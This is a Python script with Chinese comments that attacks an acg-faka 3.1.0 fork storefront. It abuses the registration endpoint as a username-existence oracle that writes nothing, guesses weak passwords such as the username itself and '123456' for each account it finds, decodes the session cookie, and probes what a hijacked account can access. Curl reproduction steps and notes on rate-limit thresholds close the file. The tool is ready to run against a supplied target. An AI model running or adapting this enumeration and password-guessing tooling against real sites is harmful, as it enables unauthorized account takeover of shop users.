#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
acg-faka 3.1.0 fork：register 零写入存在性 oracle + 用户端弱凭据验证
前置：站点 login_verification=0（无图形码）；出口 IP 300s 内 <30 次登录、单账号 <10 次。
用法：python3 acg_faka_reg_oracle_weakcred.py https://<TARGET> users.txt
"""
import sys, json, time, requests

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else "https://<TARGET>"
WORDS = [l.strip() for l in open(sys.argv[2], encoding='utf-8') if l.strip()] if len(sys.argv) > 2 else ["admin123", "admin888"]
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def exists(username):
    """
    零写入 oracle：register 先做用户名唯一性校验、后做密码长度校验。
      已存在 -> {"code":0,"msg":"该用户名已存在"}
      不存在 -> 密码长度类校验错（如「密码最少6位」），不建号、不落库
    """
    r = requests.post(f"{BASE}/user/api/authentication/register",
                      data={"username": username, "password": "1"},
                      headers={"User-Agent": UA}, timeout=15)
    try:
        j = r.json()
    except Exception:
        raise RuntimeError(f"非 JSON 响应 {r.status_code} {r.text[:120]}")
    msg = j.get("msg", "")
    if "已存在" in msg:
        return True
    if "密码" in msg or "最少" in msg or "长度" in msg:
        return False
    raise RuntimeError(f"oracle 语义未知：{r.status_code} {r.text[:200]}")

def login(username, password):
    s = requests.Session()
    r = s.post(f"{BASE}/user/api/authentication/login",
               data={"username": username, "password": password},
               headers={"User-Agent": UA, "X-Requested-With": "XMLHttpRequest"},
               timeout=15)
    try:
        j = r.json()
    except Exception:
        return None, r.text[:200]
    if j.get("code") == 200 and s.cookies.get("USER_SESSION"):
        return s, j
    return None, j

def impact(sess):
    """命中后验影响面：普通会员被 Business/供货门禁挡在 setWhere 之前"""
    r = sess.post(f"{BASE}/user/api/card/data", data={"page": 1, "limit": 5},
                  headers={"User-Agent": UA, "X-Requested-With": "XMLHttpRequest",
                           "Referer": BASE + "/user/"}, timeout=15)
    return r.status_code, len(r.content), r.text[:120]

for u in WORDS:
    try:
        ok = exists(u)
    except Exception as e:
        print(f"[!] {u}: {e}")
        continue
    print(f"[oracle] {u}: {'存在' if ok else '不存在'}")
    if not ok:
        time.sleep(3)
        continue
    # 用户名=口令 优先，再退到站点名/123456 一类
    cands = [u, "123456", "admin123"]
    for p in cands:
        sess, res = login(u, p)
        print(f"  [login] {u}/{p} -> {str(res)[:120]}")
        if sess:
            uid = "?"
            try:
                import base64
                payload = sess.cookies["USER_SESSION"].split('.')[1]
                payload += '=' * (-len(payload) % 4)
                uid = json.loads(base64.urlsafe_b64decode(payload)).get("uid")
            except Exception:
                pass
            print(f"  [HIT] {u}/{p} uid={uid} cookie={sess.cookies.get('USER_SESSION')[:40]}...")
            print(f"  [impact] card/data -> {impact(sess)}")
        time.sleep(3)

# ---------------------------------------------------------------------------
# 手工最小复现（curl）
# 判系统 / 无验证码：
#   curl -s -X POST https://<TARGET>/user/api/authentication/login \
#        -d 'username=zz_probe_nonexist&password=x'          # 回口令错误而非验证码错误
# 零写入 oracle：
#   curl -s -X POST https://<TARGET>/user/api/authentication/register -d 'username=admin123&password=1'
#     {"code":0,"msg":"该用户名已存在"}                       # 存在
#     {"code":0,"msg":"密码最少6位"}                          # 不存在
# 弱凭据命中：
#   curl -s -i -X POST https://<TARGET>/user/api/authentication/login \
#        -d 'username=admin123&password=admin123'
#     HTTP 200 / Set-Cookie: USER_SESSION=<JWT uid=...> / {"code":200,"msg":"登录成功","data":[]}
# 限流判据（第 11 次连续失败同账号）：
#   {"code":0,"msg":"登录尝试过于频繁，请稍后再试"}   (61B，X-Forwarded-For 随机化无效)
# 影响面判据（普通会员）：
#   POST /user/api/card/data page=1&limit=5 -> 97B
#   {"code":0,"msg":"您暂时没有权限使用该功能，请开通店铺后在使用该功能。"}
# ---------------------------------------------------------------------------